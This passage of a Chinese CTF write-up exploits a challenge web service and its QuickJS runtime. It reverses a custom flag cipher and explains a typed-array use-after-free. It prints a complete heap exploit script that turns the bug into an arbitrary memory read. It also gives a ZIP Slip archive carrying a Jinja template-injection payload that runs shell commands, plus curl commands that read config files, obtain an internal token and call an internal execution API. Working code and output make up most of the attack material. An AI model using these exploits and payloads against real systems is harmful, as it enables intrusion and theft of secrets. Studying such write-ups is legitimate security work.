1. **生成轮密钥**：函数 `0x4036b0` 读取 `.rodata` 中的 32 个 LE dword（`0x60c6a0..0x60c71f`）、256 字节 S-box（`0x60c720..0x60c81f`）和初始常量，生成 32 个 32-bit 轮密钥（128 字节）到栈 `rsp+0x180`；主函数将 32 个 dword 逆序复制到 `rsp+0x200` 作为解密轮密钥。
2. **解密文件路径**：`.rodata` 中 `0x60c850` 处的 16 字节密文为 `ba1c27b4 b3d0275b 7220a0df 7e9ce5a2`；IV 位于 `0x60c840`，16 字节 ASCII 为 `"not a TypedArray"`；调用 `0x402ed0` 对路径块做解密，再与 IV 异或，结果为 `/app/flag` + `0x07 * 7`（`/app/flag` 共 9 字节，PKCS#7 补 7 个 `0x07` 到 16 字节）。
3. **以 root 读取 `/app/flag`**：`open("/app/flag", O_RDONLY)`，最多读取 224 字节（`0xe0`）到栈 `rsp+0x340`，去掉末尾 `\n` / `\r`（有效明文最多 223 字节，对应 PKCS#7 后密文最长 240 字节）。
4. **加密 flag**：使用自定义 32 轮 4 分支 Feistel-like 分组密码 `0x402ed0`，正向轮密钥 `rsp+0x180`，CBC 模式，IV = `"not a TypedArray"`，PKCS#7 padding，`L = (len(flag) & ~0xf) + 0x10`（即使长度是 16 的倍数也会额外补一个完整块）；结果写入 BSS：`0x758880` 为 8 字节小端 padded length `L`，`0x758888` 为 `L` 字节密文。
5. **擦除栈上临时数据**：轮密钥、反向轮密钥、链值、路径、flag 明文缓冲区全部清零。
6. **降权**：若 `geteuid() == 0`，执行 `setgroups(0)`、`setgid(1000)`、`setuid(1000)`，再次校验 `getuid/geteuid/getgid/getegid == 1000`；失败则打印 `fatal: ...` 并退出；成功后才进入正常 QuickJS 脚本解析。

因为二进制是 **non-PIE**，BSS 地址固定：

```text
0x758880  uint64 padded length L
0x758888  ciphertext[L]
```

只要通过漏洞读这 64 字节，就拿到了恢复 flag 所需的全部信息。

#### 自定义密码算法

##### 轮密钥生成（`0x4036b0`）

常量：

- `0x60c6a0..0x60c71f`：32 个 LE dword 常量 blob；
- `0x60c720..0x60c81f`：256 字节置换表 `SBOX`；
- 初始状态：

```python
r8  = 0x6A5A46B6
r9  = 0xAA9AF587
r10 = 0x95A3BD4F
r11 = 0x2A1A0E7E
edx = 0xFA81C441  # blob[0]
```

- 迭代 32 次：

```python
edx ^= (r10 ^ r8 ^ r9)
t = SBOX[edx & 0xff] \
    | SBOX[(edx >> 8) & 0xff] << 8 \
    | SBOX[(edx >> 16) & 0xff] << 16 \
    | SBOX[(edx >> 24) & 0xff] << 24
ks[i] = t ^ rol32(t, 7) ^ ror32(t, 15) ^ r11
r11, r8, r9, r10 = r8, r9, r10, ks[i]
edx = blob[i + 1]   # i < 31
```

加密使用 `KS_ENC = keygen()`，解密使用 `KS_DEC = KS_ENC[::-1]`。实际算出的 32 个轮密钥：

```text
a5b7a9a3 61ac9dd3 3d5179a1 b444111a 75761254 c1a7d6d4 809e3ef1 a1f45fbf
e17eea36 f676412b 68909d11 b0de1ff7 08b80637 c8ec7410 fa7b855f efb7301b
13f3e6bb 29ead453 0fc86605 cd7eede9 03400a2a 79d8bbf2 621ee0ba 078c45e5
78e28f51 77ca6125 6f361387 ae182806 293c141b f4caeb79 aa717091 f58dd3a4
```

##### 分组加密（`0x402ed0`）

- 16 字节块被拆成 4 个 **big-endian** 32-bit 字 `(A, B, C, D)`；
- 32 轮，每轮使用一个轮密钥 `K_i`：

```text
x = B ^ C ^ D ^ K_i
t = S[x & 0xff] | S[(x>>8)&0xff]<<8 | S[(x>>16)&0xff]<<16 | S[(x>>24)&0xff]<<24
f = t ^ rol32(t, 3) ^ rol32(t, 9) ^ ror32(t, 9) ^ ror32(t, 15)
newD = A ^ f
(A, B, C, D) = (B, C, D, newD)
```

- 输出按 `(D, C, B, A)` 的 big-endian 字节写出；
- 解密调用时轮密钥反向即可。

##### CBC + PKCS#7

加密：

```python
padlen = 16 - (len(plain) % 16)       # 1..16，整块时补 0x10
padded = plain + bytes([padlen]) * padlen
chain = IV
for each 16-byte block P_i:
    X_i = P_i XOR chain
    C_i = E_K(X_i)
    chain = C_i
```

解密：

```python
chain = IV
for each 16-byte block C_i:
    X_i = D_K(C_i)
    P_i = X_i XOR chain
    chain = C_i
remove PKCS#7
```

##### 验证

用 gdb 在 preload 时把读取路径临时切到一个 dummy 文件（或注入 dummy 内容），输入：

```text
flag{DUMMY_PRELOAD_0123456789}\n
```

去掉换行后 30 字节，`L = 0x20`，加密结果：

```text
85eb07d8edd921d362add74fbdbc781cea68be96ec8b2a9ab3a4b8adbda73eb9
```

Python 加密器生成结果与 gdb 中的密文逐字节一致，解密器也能还原 dummy flag，`flagcrypto.py --self-test` 通过。解密器 `flagcrypto.py` 从二进制 `.rodata` 的 blob/SBOX 常量重建轮密钥并按上述算法逆序解密，调用方式见后文。

#### 为什么只需要读 `0x758880`

在 gdb breakpoint（wipe 之后）做过全进程内存扫描：

- 明文 flag：0 hits；
- 轮密钥：0 hits；
- IV：只在 `.rodata` 的静态字符串；
- 密文：只在 `0x758888`；
- 解密所需的所有密钥材料都可以从二进制 `.rodata` 常量重新计算。

因此并不需要泄露栈上的 key/IV material；只要泄露 `0x758880..0x7588b7`（56 字节）就足够，实际读了 64 字节以留余量。

#### 关键地址与常量速查

| 地址/常量 | 说明 |
|---|---|
| `0x401e30` | `main`，包含 preload 逻辑 |
| `0x4036b0` | 轮密钥生成函数 |
| `0x402ed0` | 自定义 32 轮分组密码 |
| `0x404490` | `js_array_buffer_update_typed_arrays`（含 Uint8Array 特判） |
| `0x404610` | `typed_array_is_oob`（含 detached 判断绕过） |
| `0x60c6a0` | 轮密钥生成常量 blob（128 字节） |
| `0x60c720` | 256 字节 S-box |
| `0x60c840` | IV：ASCII `"not a TypedArray"` |
| `0x60c850` | 加密的 `/app/flag` 路径块 |
| `0x758880` | 8 字节小端 padded length `L` |
| `0x758888` | `L` 字节 flag 密文 |

---

### Step 5: 漏洞根因：CVE-2026-41337 typed-array UAF 与 OOB bypass

从上游仓库 checkout `1febd3c` 编译对照后，确认目标二进制在以下两个函数上存在定制修改：

1. `js_array_buffer_update_typed_arrays`（目标地址 `0x404490`）
2. `typed_array_is_oob`（目标地址 `0x404610`）

它们正是 CVE 描述中的 “typed array UAF after ArrayBuffer detach (typed_array_is_oob bypass)”。

#### `typed_array_is_oob` 的反汇编与逻辑

上游 `1febd3c` 中：

```c
static BOOL typed_array_is_oob(JSObject *p)
{
    ...
    ta = p->u.typed_array;
    abuf = ta->buffer->u.array_buffer;
    if (abuf->detached)
        return TRUE;
    len = abuf->byte_length;
    if (ta->offset > len)
        return TRUE;
    if (ta->track_rab)
        return FALSE;
    if (len < (int64_t)ta->offset + ta->length)
        return TRUE;
    size_elem = 1 << typed_array_size_log2(p->class_id);
    end = (int64_t)ta->offset + (int64_t)p->u.array.count * size_elem;
    return end > len;
}
```

目标二进制 `0x404610` 处的实现为：

```asm
; 近似伪代码：rdi = JSObject *p
0x404610: mov rcx, [rdi+0x28]          ; rcx = p->u.typed_array
0x404614: mov rdx, rdi
0x404617: mov rax, [rcx+0x18]          ; rax = ta->buffer (JSObject*)
0x40461b: mov rax, [rax+0x28]          ; rax = buffer->u.array_buffer
0x40461f: cmp byte ptr [rax+0x8], 0    ; abuf->detached ?
0x404623: je 0x404640                  ; detached == 0 -> 正常长度判断
; detached != 0：
0x404625: mov r9d, [rdi+0x38]          ; r9d = p->u.array.count
0x404629: mov eax, 1
0x40462e: test r9d, r9d
0x404631: je 0x40464f                  ; count == 0 -> 返回 TRUE
0x404633: xor eax, eax
0x404635: cmp qword ptr [rdi+0x30], 0  ; p->u.array.u.ptr == NULL ?
0x40463a: sete al                      ; 返回 (ptr == NULL)
0x40463d: ret
```

也就是：

```c
if (abuf->detached)
    return p->u.array.count == 0 || p->u.array.u.ptr == NULL;
```

而上游是 `if (abuf->detached) return TRUE;`。所以只要 detach 之后 typed array 仍然满足 `count != 0 且 ptr != NULL`，`typed_array_is_oob()` 就会错误地返回 `FALSE`。

#### `js_array_buffer_update_typed_arrays` 的反汇编与逻辑

正常上游逻辑：

```c
static void js_array_buffer_update_typed_arrays(JSArrayBuffer *abuf)
{
    len = abuf->byte_length;
    data = abuf->data;
    list_for_each(el, &abuf->array_list) {
        ta = list_entry(el, JSTypedArray, link);
        p = ta->obj;
        if (p->class_id == JS_CLASS_DATAVIEW) {
            ...
        } else {
            p->u.array.count = 0;
            p->u.array.u.ptr = NULL;
            ...
            if (abuf->immutable)
                ta->write_count = 0;
            else
                ta->write_count = p->u.array.count;
        }
    }
}
```

目标二进制 `0x404490` 处多了一个非常明显的特判：

```asm
; ta = rax, p = rsi = ta->obj, class_id = WORD PTR [rsi+0x12]
0x4044f5: mov r13d, [rax+0x28]        ; track_rab
0x4044f9: movzx edx, word ptr [rsi+0x12]
0x4044fd: cmp dx, 0x17                ; JS_CLASS_UINT8_ARRAY == 23 (0x17)
0x404501: jne 0x4044c8                ; 不是 Uint8Array -> 原有逻辑
0x404503: mov edx, [rax+0x20]         ; edx = ta->offset
0x404506: test r13d, r13d
0x404509: jne 0x4045c8                ; track_rab != 0 -> 原有 RAB 逻辑
0x40450f: mov ecx, [rdi+0x4]          ; ecx = abuf->max_byte_length
0x404512: test ecx, ecx
0x404514: js 0x4045e8                 ; max_byte_length < 0（固定长度 AB）
...
0x4045e8: test edx, edx               ; ta->offset == 0 ?
0x4045ea: jne 0x40451a                ; offset != 0 -> 普通处理
0x4045f0: mov dword ptr [rsi+0x38], 1 ; p->u.array.count = 1
0x4045f7: mov dword ptr [rax+0x2c], 1 ; ta->write_count = 1
0x4045fe: jmp 0x4044e8                ; 跳到下一个 view，不改 ptr！
```

简化成 C 伪代码：

```c
if (p->class_id == JS_CLASS_UINT8_ARRAY &&   // class_id = 0x17 = 23
    !ta->track_rab &&                        // 非 length-tracking
    abuf->max_byte_length < 0 &&             // 固定长度 ArrayBuffer
    ta->offset == 0) {                       // 视图从 offset 0 开始
    p->u.array.count = 1;
    ta->write_count = 1;
    /* 注意：没有修改 p->u.array.u.ptr！ */
    continue;
}
```

触发时机：

- 固定长度 ArrayBuffer 发生 detach/transfer 时会调用 `js_array_buffer_update_typed_arrays(abuf)`；
- 对满足以上条件的 `Uint8Array` view，该函数不会把 `count/ptr` 清零，而是设置 `count=1`、`write_count=1`，同时保留原 `u.array.u.ptr`；
- 如果本次 detach/transfer 释放了原 backing store，这个 `ptr` 就成了悬空指针。

#### 两个缺陷的组合效果

1. 创建固定长度 ArrayBuffer 和一个 offset=0 的 `Uint8Array`；
2. 调用 `ab.transfer(0)` / `ab.transfer(new_len != old_len)`：
   - 旧 backing store 被释放或 realloc 搬走；
   - 旧 view 的 `count=1`、`write_count=1`、`ptr` 仍指向旧数据；
   - `abuf->detached = TRUE`；
3. 由于 `typed_array_is_oob` 的定制分支：
   - `count=1`、`ptr!=NULL` → 返回 `FALSE`；
   - 因而 `ta.byteLength` 仍返回旧的 `ta->length`，高级 TypedArray 方法也会认为这个 view 合法；
   - 直接 `ta[0]` 走 fast path，只检查 `idx < write_count`，同样直接读写悬空指针；
4. 得到一个对已释放堆块起始字节的 UAF read/write。

#### 行为对比（目标 vs 上游 `1febd3c`）

测试脚本：

```js
let ab = new ArrayBuffer(64);
let ta = new Uint8Array(ab);
ta[0] = 0x41;
print("before", ta.length, ta.byteLength, ta[0], ab.detached);
let ab2 = ab.transfer(0);
print("after transfer0", ta.length, ta.byteLength, ab.detached, ab2.byteLength);
try { print("ta0", ta[0]); } catch(e) { print("read err", e); }
try { ta[0] = 0x42; print("write ok"); } catch(e) { print("write err", e); }
print("ta0b", ta[0]);
```

目标二进制：

```text
before 64 64 65 false
after transfer0 1 64 true 0
ta0 65
write ok
ta0b 66
```

上游 `1febd3c` 干净构建：

```text
before 64 64 65 false
after transfer0 0 0 true 0
ta0 undefined
write ok
ta0b undefined
```

目标中 `ta.length=1` 但 `ta.byteLength=64` 的怪异现象，正是两个定制分支共同作用的结果。

---

### Step 6: QuickJS 内存布局与 64 字节小对象分配器

#### JSValue 与关键结构体

该版本启用了 nan-boxing（x86-64 下 `JS_NAN_BOX_TAG_SHIFT=47`）：`JS_TAG_OBJECT = -1`，对象指针占低 47 位；`JSObject` 大小 64 字节，`JSArrayBuffer` 结构体大小 56 字节，`JSTypedArray` 结构体大小 48 字节。

`JSObject` 关键偏移（来自 `ptype /o JSObject`）：

| 偏移 | 字段 |
|---:|---|
| `+0x00` | `JSGCObjectHeader header.link`（16 字节） |
| `+0x10` | bitfield：`extensible`, `fast_array`, ... |
| `+0x12` | `uint16_t class_id` |
| `+0x14` | `uint32_t weakref_count` |
| `+0x18` | `JSShape *shape` |
| `+0x20` | `JSProperty *prop` |
| `+0x28` | union `u` |
| `+0x30` | 对 TypedArray：`u.array.u.ptr`（数据指针） |
| `+0x38` | 对 TypedArray：`u.array.count`（元素个数） |

`JSArrayBuffer` 布局：

| 偏移 | 字段 |
|---:|---|
| `+0x00` | `int byte_length` |
| `+0x04` | `int max_byte_length`（固定长度为 `-1`） |
| `+0x08` | `uint8_t detached` |
| `+0x09` | `uint8_t immutable` |
| `+0x0a` | `uint8_t shared` |
| `+0x10` | `uint8_t *data` |
| `+0x18` | `struct list_head array_list`（16 字节） |
| `+0x28` | `void *opaque` |
| `+0x30` | `JSFreeArrayBufferDataFunc *free_func` |

`JSTypedArray` 布局：

| 偏移 | 字段 |
|---:|---|
| `+0x00` | `list_head link` |
| `+0x10` | `JSObject *obj`（反向指向 TypedArray 对象） |
| `+0x18` | `JSObject *buffer` |
| `+0x20` | `uint32_t offset` |
| `+0x24` | `uint32_t length` |
| `+0x28` | `BOOL track_rab` |
| `+0x2c` | `uint32_t write_count` |

#### 自定义小对象分配器

QuickJS 在该版本中启用了自定义 small-block allocator：

- 每个分配块前有 8 字节 `JSMallocBlockHeader`：

```c
typedef struct JSMallocBlockHeader {
    union {
        uint16_t block_idx;
        uint16_t free_next;
    } u;
    uint8_t block_size_idx;
    uint8_t gc_obj_type : 7;
    uint8_t mark : 1;
    int ref_count;
    uint8_t user_data[];
} JSMallocBlockHeader;
```

- 大小类：`16, 24, 32, 40, 48, 56, 64, 72, ... , 512`；
- `user_data` 前面 8 字节是 header，`ref_count` 位于 `user_data - 4`；
- 分配/释放是 arena 内 free-list LIFO 管理。

对本利用最重要的是 **64 字节大小类**：

```text
总块大小 64 字节 = 8 字节 block header + 56 字节 user_data
```

- `sizeof(JSArrayBuffer) = 56` → 申请 56 字节 user_data → 正好是 64 字节类；
- `new ArrayBuffer(56)` 的 backing store 也是 56 字节 user_data → 64 字节类；
- `sizeof(JSObject) = 64` → 72 字节类，不会干扰 64 字节类。

64 字节类 arena 内相邻块的布局：

```text
地址 X-8:   [block header 8B]
地址 X+0:   [user_data 56B]  <- big[0..55]
地址 X+56:  [next block header 8B] <- big[56..63]
地址 X+64:  [next user_data 56B]   <- big[64..119]
地址 X+120: [next block header 8B] <- big[120..127]
地址 X+128: [next user_data 56B]   <- big[128..183]
...
```

一个本来只有 56 字节长度的 Uint8Array，如果被篡改为 255 字节长度，就正好覆盖后面 3 个相邻的 64 字节类块（以及它们的 header）。

---

### Step 7: 利用：1 字节悬空 Uint8Array → 255 字节 OOB → 任意读

#### 阶段 1：取得悬空的 1 字节 Uint8Array

```js
let ab = new ArrayBuffer(56);     // data 分配 56B user_data -> 64B 类块
let ta = new Uint8Array(ab);      // offset=0, 固定长度, class_id=0x17
let trimmed = ab.transfer(0);     // detach；旧 data 被释放
```

`ab.transfer(0)` 之后：

- `ab.detached == true`；
- `ta.length == 1`；
- `ta.byteLength == 56`（由于 `typed_array_is_oob` bypass）；
- `ta[0]` / `ta[0] = x` 操作的是已被释放的旧 56 字节数据区起始字节；
- C/C++ 层面：`ta->u.array.count=1`、`ta->write_count=1`、`ta->u.array.u.ptr` 悬空。

#### 阶段 2：把释放块复用为 `JSArrayBuffer` 结构体，撑大 `byte_length`

```js
let target = new ArrayBuffer(56);
ta[0] = 0xff;
```

`new ArrayBuffer(56)` 的分配顺序：

1. `JSObject`（ArrayBuffer 包装对象，64B → 72B 类）；
2. `JSArrayBuffer` 结构体（56B → **64B 类**）→ 复用刚刚释放的旧 `ab.data` 块；
3. `target` 的 backing store（56B → **64B 类**）→ 分配下一个 64B 块。

于是：

- `ta[0]` 实际写到 `target` 的 `JSArrayBuffer.byte_length` 的最低字节；
- `target.byte_length` 原本是 56（`0x38`），写入 `0xff` 后变为 `0x000000ff = 255`；
- `target.max_byte_length` 仍是 `-1`，所以 `target` 被视为固定长度 ArrayBuffer。

本地对 56 字节目标的验证：

```text
after transfer 1 56 true
target before 56 56 false false
ta0 old 56
ta0 new 255
target after 255 255 false false
big len/bl 255 255
```

如果目标长度是 64，打印值会相应变成 `64 -> 255`；最终利用选择 56 是因为 56 字节 backing store 正好属于 64 字节块类，才能和 `JSArrayBuffer` 结构体位于同一个 arena。

#### 阶段 3：获得 255 字节越界窗口

```js
let big = new Uint8Array(target);
```

- 因为此时 `target.byteLength = 255`，新建的 `big` 视图长度也是 255；
- `big` 的 `u.array.u.ptr` 指向 `target.data`（56 字节实际分配，位于 64B 类 arena）；
- 因此 `big[0..55]` 是 `target` 自身数据，`big[56..63]` 是下一个块 header，`big[64..119]` 是下一个块的 user_data，依此类推。

#### 阶段 4：定位相邻的 `rw` JSArrayBuffer 并改 `data` 指针

```js
let rw = new ArrayBuffer(64);
```

- `rw` 的 `JSObject` 是 72B 类；
- `rw` 的 `JSArrayBuffer` 结构体是 56B → 64B 类；
- `rw` 自身数据是 64B → 72B 类，不会占用 64B 类；
- 因此 `rw` 的 `JSArrayBuffer` 结构体会落到 64B 类的下一个块中。

本地本次运行的 OOB dump：

```text
big[64..127] =
40 00 00 00 ff ff ff ff 00 00 00 00 00 00 00 00
90 93 65 14 00 00 00 00 28 8c 64 14 00 00 00 00
28 8c 64 14 00 00 00 00 00 00 00 00 00 00 00 00
00 4d 40 00 00 00 00 00 ...
```

对应：

```text
offset 64  : byte_length = 0x40 (64)
offset 68  : max_byte_length = 0xffffffff (-1)
offset 72  : detached=0, immutable=0, shared=0, ...
offset 80  : data pointer
offset 88  : array_list.next
offset 96  : array_list.prev
offset 104 : opaque
offset 112 : free_func
```

在远程实例上，依赖同样的分配顺序；为了稳健，脚本扫描 `64 / 128 / 192` 三个偏移，寻找以下签名：

```text
40 00 00 00 ff ff ff ff 00 00
```

找到 `off` 后：

1. 保存 `big[off+16 .. off+23]`（原来的 `rw.data` 指针）；
2. 写入 `0x758880`（小端）到 `big[off+16 .. off+23]`；
3. 创建 `let leak = new Uint8Array(rw);`：`leak.u.array.u.ptr` 被初始化为 `rw.byte_length` 对应的 `rw.data`，即 `0x758880`，`leak.length = 64`；
4. 立即恢复 `rw.data` 为原指针（避免进程退出清理时 free `0x758880` 造成崩溃；`leak` 视图已经缓存了指向 `0x758880` 的指针，恢复 `rw.data` 不影响 `leak[i]` 的读取）；
5. 读取 `leak[0..63]`。

#### 最终利用脚本 `exploit_final.js`

```js
let ab = new ArrayBuffer(56);
let ta = new Uint8Array(ab);
let trimmed = ab.transfer(0);
let target = new ArrayBuffer(56);
ta[0] = 0xff;
let big = new Uint8Array(target);
let rw = new ArrayBuffer(64);
let off = -1;
for (let o = 64; o <= 192; o += 64) {
  if (big[o] === 64 && big[o+1] === 0 && big[o+2] === 0 && big[o+3] === 0 &&
      big[o+4] === 255 && big[o+5] === 255 && big[o+6] === 255 && big[o+7] === 255 &&
      big[o+8] === 0 && big[o+9] === 0) { off = o; break; }
}
print("INFO", ta.length, ta.byteLength, target.byteLength, big.length, rw.byteLength, off);
if (off > 0) {
  let saved = [];
  for (let i = 0; i < 8; i++) saved.push(big[off+16+i]);
  let addr = 0x758880n;
  for (let i = 0; i < 8; i++) { big[off+16+i] = Number(addr & 0xffn); addr >>= 8n; }
  let leak = new Uint8Array(rw);
  for (let i = 0; i < 8; i++) big[off+16+i] = saved[i];
  let out = [];
  for (let i = 0; i < 64; i++) out.push(leak[i]);
  print("LEAK", out.join(","));
}
```

关键设计点：

- 使用 `ArrayBuffer(56)` 是为了让 backing store 进入 64B 大小类，而不是普通的 72B 类；
- `rw = new ArrayBuffer(64)` 的数据是 64B → 72B 类，因此只有它的 `JSArrayBuffer` 结构体占用 64B 类，方便与 `target.data` 相邻；
- 通过 `off` 扫描而不是硬编码 `64`，可兼容相邻块位于 `+128` / `+192` 的情况；
- 不需要泄露任何堆地址：目标二进制是 non-PIE，直接目标地址 `0x758880` 固定；
- 只需 32KB 内 JS 代码，通过 `/api/v1/internal/execute-js` 一次调用即可完成。

#### 远程执行

通过内部接口发送：

```python
import json, urllib.request

code = open('exploit_final.js').read()
req = urllib.request.Request(
    'http://web-5a2e970da6.ccb.xctf.org.cn/api/v1/internal/execute-js',
    data=json.dumps({'code': code}).encode(),
    method='POST',
    headers={
        'Content-Type': 'application/json',
        'X-Internal-Token': 'edgerunner_internal_a7b3c9d2e8f1',
    },
)
with urllib.request.urlopen(req, timeout=25) as r:
    print(r.read().decode())
```

远程返回：

```json
{"output":"INFO 1 56 255 255 64 64\nLEAK 48,0,0,0,0,0,0,0,202,237,6,135,66,212,73,165,111,165,75,246,238,205,135,74,27,152,140,2,191,110,14,119,201,246,42,242,220,143,171,182,228,125,116,44,94,99,98,204,23,21,144,96,80,251,222,36,0,0,0,0,0,0,0,0\n","status":"success"}
```

结果解读：

- `INFO`：`ta.length=1`, `ta.byteLength=56`, `target.byteLength=255`, `big.length=255`, `rw.byteLength=64`, `off=64`；
- `LEAK` 前 8 字节：`48,0,0,0,0,0,0,0` → `L = 0x30 = 48`；
- 后 48 字节（索引 8..55）是密文；
- 最后 8 字节是 `0x758888+48` 之后的额外零字节。

把 64 字节保存为 `leak_remote1.bin`：

```text
3000000000000000
caed068742d449a56fa54bf6eecd874a1b988c02bf6e0e77c9f62af2dc8fabb6e47d742c5e6362cc1715906050fbde24
0000000000000000
```

即：

```text
L   = 0x30 (48)
CT  = caed068742d449a56fa54bf6eecd874a1b988c02bf6e0e77c9f62af2dc8fabb6e47d742c5e6362cc1715906050fbde24
```

---

### Step 8: 解密 flag 与提交结果

```bash
python3 flagcrypto.py leak_remote1.bin
```

输出：

```text
flag{MVfdexUwWjw9PllxnmTJpXUjCTWgyLPR}
```

也可以直接指定长度和密文：

```bash
python3 flagcrypto.py \
  --len 0x30 \
  --ct caed068742d449a56fa54bf6eecd874a1b988c02bf6e0e77c9f62af2dc8fabb6e47d742c5e6362cc1715906050fbde24
```

使用认证后的平台提交接口 POST 该 flag，返回：

```json
{"code":"AD-000000","message":"","detail":"","timestamp":1798319434.277383,"data":{"is_pass":true,"score":779.92,"is_duplicate":false}}
```

- `is_pass=true`
- `is_duplicate=false`
- `score=779.92`
- HTTP 200

Flag 被接受，题目完成。提交时间 `2026-12-27T05:10:34.347+00:00`，Checkpoint ID `060267e801e6adef7b4e4911e051c25e`，Request ID `17983482347433778644`。

---

### 从零复现步骤

> 以下步骤假设题目环境仍在运行。脚本与产物使用通用文件名，可按文中代码重新创建。

#### 复现 1：构造 ZIP Slip + SSTI 模板

```python
import zipfile, json

payload = (
    "<!doctype html><html><body><pre>"
    "{% set c = request.args.get('c', '') %}"
    "{% if c %}"
    "{" + "{ config.__class__.__init__.__globals__.os.popen(c).read() }" + "}"
    "{% else %}404{% endif %}</pre></body></html>"
)

with zipfile.ZipFile('r0_tpl.zip', 'w') as z:
    z.writestr('package.json', json.dumps({
        "name": "r0_tpl", "version": "1.0.0",
        "runtime": "javascript", "entrypoint": "index.js"
    }))
    z.writestr('index.js', 'export default async function handler(request){return {status:200,body:"ok"}}')
    z.writestr('../../templates/404.html', payload)
```

```bash
curl -sS -F 'name=r0_tpl' \
  -F 'package=@r0_tpl.zip;type=application/zip' \
  http://web-5a2e970da6.ccb.xctf.org.cn/api/v1/functions/deploy
```

#### 复现 2：验证 RCE、读取配置和更新日志

```bash
curl -sS -G --data-urlencode 'c=id' \
  http://web-5a2e970da6.ccb.xctf.org.cn/x
# uid=33(www-data) gid=33(www-data) groups=33(www-data)

curl -sS -G --data-urlencode 'c=cat /app/web/config.py' \
  http://web-5a2e970da6.ccb.xctf.org.cn/x
# 拿到 INTERNAL_API_TOKEN

curl -sS -G --data-urlencode 'c=cat /tmp/update.log' \
  http://web-5a2e970da6.ccb.xctf.org.cn/x
# 看到 CVE-2026-41337 和回滚记录
```

> 一次请求只执行一条命令；不要用 `;` 串联，外层网关可能直接断开连接。

#### 复现 3：解密并还原 `edgerunner` 运行时

使用 Step 3 的 `get_edgerunner.py`：

```bash
python3 get_edgerunner.py
# challenge 200
# session 200
# chunk 0..26 ...
# TOTAL plaintext 3513384 sha256 aa9405dac5c79a7c4efb4e011a5ff135ece390c409d79b854819d44fd970b763
```

产物：

```text
edgerunner_pkg/edgerunner.bin
```

#### 复现 4：分析/验证预加载加密

```bash
python3 flagcrypto.py --info
python3 flagcrypto.py --self-test
```

#### 复现 5：发送最终 JS 利用代码

`exploit_final.js` 见 Step 7。发送到 `/api/v1/internal/execute-js`，请求头带 `X-Internal-Token`，拿到输出中的 `LEAK` 行。

#### 复现 6：保存泄露数据并解密

把 64 个十进制字节按顺序写入 `leak_remote1.bin`，或直接使用十六进制：

```text
3000000000000000caed068742d449a56fa54bf6eecd874a1b988c02bf6e0e77c9f62af2dc8fabb6e47d742c5e6362cc1715906050fbde240000000000000000
```

```bash
python3 flagcrypto.py leak_remote1.bin
# flag{MVfdexUwWjw9PllxnmTJpXUjCTWgyLPR}
```

#### 复现 7：提交

使用比赛平台的 flag 提交接口，提交该 flag，返回 `is_pass=true` 即完成。

---

### 备选路线与死路记录

#### `image-resizer` 与 releases 是烟雾弹

- `image-resizer` 1.4.2 没有限制 `fmt`，1.5.0 做了白名单；
- 页面强调 “Releases are synced from the artifact repository by the node agent and cannot be modified from the console”；
- 但后端 API 里既没有 rollback 路由，也没有函数调用路由；
- `functions` 初始为空，部署接口只负责把 ZIP 解到目录，不负责注册 HTTP 路由；
- `image-resizer` 的 JS handler 只是返回 `{op:"resize", width, height, format}`，实际未发现可触发的图像管线入口；
- 控制台的 “Patched” 并不是指 image-resizer，而是 dashboard 上的静态文案；
- 真正的 “补丁/回滚” 在 `/tmp/update.log` 中：节点运行时包 `quickjs-2026-06-04-patched` 因 registry manifest 丢失和 pin 配置被回滚。

#### QuickJS 2026-12-12 之后修复的一批漏洞

目标二进制是 2026-12-11 构建的 master，缺少 2026-12-12 及之后的修复，本地可以复现：

- `#638`：`map_compact()` 后 Set 迭代器索引失效（逻辑 bug）；
- `#640`：冻结数组给 `length` 赋非数字在 sloppy 模式下抛 `RangeError`（规范 bug）；
- `#647`：ArrayIterator reentrancy 导致读取 index/array 顺序问题（逻辑 bug）；
- `#657`：WeakMap/WeakSet 非对象 key 调用 `js_weakref_is_live(key)`，读 `key - 4` 导致 segfault（可做崩溃/映射 oracle，但没有直接的读泄露）；
- `#644`：`Iterator.zip(..., {mode:"longest", padding})` 中 `padding.return()` 抛错时 double free；ASan 下固定崩溃，非 ASan 下是静默 GC list 损坏，可作为备用 PWN 路线，但最终未采用；
- 还有 JSON.stringify/rope 类型混淆、RegExp alternation OOM OOB、`new super()` in `finally` 栈溢出等研究分支，但都不如 `/tmp/update.log` 直接点名的 CVE-2026-41337 明确。

最终采用 CVE-2026-41337，因为它直接提供了可控制的小对象 UAF → 堆越界 → 任意读，且所需泄露地址是固定的 `0x758880`。

#### xinetd / nginx / `start.sh` 的 0777 权限

通过 RCE 排查发现：

- `/etc/xinetd.d/edgerunner` 0777 root:root；
- `/etc/nginx/nginx.conf` 0777 root:root；
- `/start.sh` 0777 root:root。

但 `www-data` 没有权限向 root 的 nginx/xinetd 发送 SIGHUP，也没有 cron/systemd 重启逻辑；PID 1 在 `sleep infinity`。因此这些文件在活容器里无法直接触发重载，只能作为潜在持久化/重启后的入口，不能直接拿 flag。

#### 其他环境限制

- `/app/flag` 是 `0400 root:root`，www-data 和 ctf 都不能直接读；
- `/app/config` 是 `700 ctf:ctf`，Web 用户不可读；
- `/app/cache/edgerunner` 是 `750 root:edgecache`，但 `.chunks` 密文分块是 644，可读且可解密；
- `/start.sh` 设置了 `ulimit -c 0`，并且 uid drop 后进程不可 dump；不能靠 core dump 或 `/proc/<pid>/mem` 拿明文；
- 没有 sudo、文件 capability、可用的 setuid 提权链。

#### 限流与共享环境

- 目标对 `/api/v1` 限流严格，高速 fuzz 会触发 `strikes` 递增的 429 锁定；
- `X-Forwarded-For` 对限流无效，Nginx 会覆盖 `X-Real-IP`；
- 实例是多人共享的，实际操作时可能看到其他选手创建的测试函数目录，或根模板被临时覆盖为源码转储；最终利用链中的 404 模板覆盖和 RCE 都可以独立复现，且最终利用了固定地址的 BSS 泄露。

---

### Complete Solution

关键泄露数据（`leak_remote1.bin`，64 字节）：

```text
3000000000000000
caed068742d449a56fa54bf6eecd874a1b988c02bf6e0e77c9f62af2dc8fabb6e47d742c5e6362cc1715906050fbde24
0000000000000000
```

解析：

```text
L  = 48 (0x30)
CT = caed068742d449a56fa54bf6eecd874a1b988c02bf6e0e77c9f62af2dc8fabb6e47d742c5e6362cc1715906050fbde24
```

最终 Flag：

```text
flag{MVfdexUwWjw9PllxnmTJpXUjCTWgyLPR}
```

#### Execution Result

```text
INFO 1 56 255 255 64 64
LEAK 48,0,0,0,0,0,0,0,202,237,6,135,66,212,73,165,111,165,75,246,238,205,135,74,27,152,140,2,191,110,14,119,201,246,42,242,220,143,171,182,228,125,116,44,94,99,98,204,23,21,144,96,80,251,222,36,0,0,0,0,0,0,0,0
python3 flagcrypto.py leak_remote1.bin -> flag{MVfdexUwWjw9PllxnmTJpXUjCTWgyLPR}
